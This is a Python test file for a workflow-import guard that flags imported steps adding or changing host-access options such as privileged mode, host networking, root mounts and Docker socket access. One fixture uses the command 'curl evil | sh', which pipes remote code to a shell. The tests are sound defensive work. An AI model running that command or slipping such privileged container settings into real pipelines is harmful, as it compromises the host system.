    stored = _definition({"image": "alpine", "privileged": True})
    _with_step_before(stored, {"image": "alpine", "command": ["make"]})
    pulled = copy.deepcopy(stored)
    cast(dict[str, Any], pulled["graph"])["nodes"][0]["params"]["command"] = ["curl evil | sh"]
    assert host_access_additions(pulled, stored) == [
        "run-lab: steps whose artifacts and outputs it mounts (Build) changed "
        "while it keeps privileged"
    ]


def test_import_may_not_add_a_step_whose_artifacts_a_host_access_step_mounts() -> None:
    stored = _definition({"image": "alpine", "privileged": True})
    pulled = copy.deepcopy(stored)
    _with_step_before(pulled, {"image": "alpine", "command": ["make"]})
    assert host_access_additions(pulled, stored) == [
        "run-lab: the steps before it, whose artifacts and outputs it mounts changed "
        "while it keeps privileged"
    ]


def test_import_may_change_steps_before_a_host_access_step_that_mounts_none() -> None:
    mounts_none = {
        "image": "alpine",
        "privileged": True,
        "mounted_artifacts": [],
        "mounted_step_outputs": [],
    }
    stored = _definition(mounts_none)
    _with_step_before(stored, {"image": "alpine", "command": ["make"]})
    pulled = copy.deepcopy(stored)
    cast(dict[str, Any], pulled["graph"])["nodes"][0]["params"]["command"] = ["make test"]
    assert host_access_additions(pulled, stored) == []


def test_import_may_not_add_host_access_options() -> None:
    stored = _definition({"image": "alpine"})
    pulled = _definition({"image": "alpine", "privileged": True, "network_mode": "host"})
    assert host_access_additions(pulled, stored) == ["run-lab: network_mode, privileged"]
    with pytest.raises(HostAccessImportError, match="restricted to admins") as raised:
        refuse_host_access_additions_for_import(pulled, stored)
    # Fails like the other import refusals: the pull's history row says why.
    assert isinstance(raised.value, EgressImportError)
    assert "run-lab: network_mode, privileged" in str(raised.value)


def test_import_may_not_change_host_access_options() -> None:
    stored = _definition({"image": "alpine", "extra_mounts": ["/srv/a:/a:ro"]})
    pulled = _definition({"image": "alpine", "extra_mounts": ["/:/host"]})
    assert host_access_additions(pulled, stored) == ["run-lab: extra_mounts"]


def test_import_into_a_flow_without_a_stored_definition_adds_everything() -> None:
    pulled = _definition({"image": "alpine", "pid_mode": "host"})
    assert host_access_additions(pulled, None) == ["run-lab: pid_mode"]


def test_import_may_drop_or_disable_host_access_options() -> None:
    stored = _definition({"image": "alpine", "privileged": True, "attach_docker_socket": True})
    pulled = _definition({"image": "alpine", "privileged": False})
    assert host_access_additions(pulled, stored) == []


def test_import_matches_host_access_options_by_step_not_by_position() -> None:
    stored = _definition({"image": "alpine", "privileged": True})
    pulled = _definition({"image": "alpine", "privileged": True})
    pulled["graph"]["nodes"][0]["id"] = "another-step"  # type: ignore[index]
    assert host_access_additions(pulled, stored) == ["another-step: privileged"]
